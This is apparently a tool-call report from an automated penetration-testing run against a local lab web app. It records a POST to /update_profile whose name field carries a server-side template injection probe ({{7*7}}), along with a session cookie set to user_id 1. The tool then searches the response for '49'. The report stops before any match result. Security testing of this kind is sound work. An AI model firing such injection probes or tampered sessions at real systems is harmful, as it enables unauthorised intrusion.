# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EL7kMIPfEfeOw8LU5B7Vb0M3PX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: "49"
method: POST
post-params: name={{7*7}}&lastname=Doe&email=john@example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/update_profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/update_profile)
[info] request packet (449 bytes):
POST /update_profile HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
Content-Length: 123

name=%7B%7B7%2A7%7D%7D&lastname=Doe&email=john%40example.com&loan_amount=10000.0&loan_term_months=60&monthly_payment=212.47
[info] remote 127.0.0.1:32788 is open
[info] dns: 212ns, connect: 164.985µs, server: 18.543362ms, total: 19.914723ms
[info] response: HTTP/1.1 200 OK (body size: 5257)
[info] request packet [size:449] saved to /home/djx/yakit-projects/temp/http-request-2208805674.txt
[info] response packet [size:5501] saved to /home/djx/yakit-projects/temp/http-response-3051334440.txt
[info] response packet too large (5501 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: 49
``````````

## STDERR

(empty)
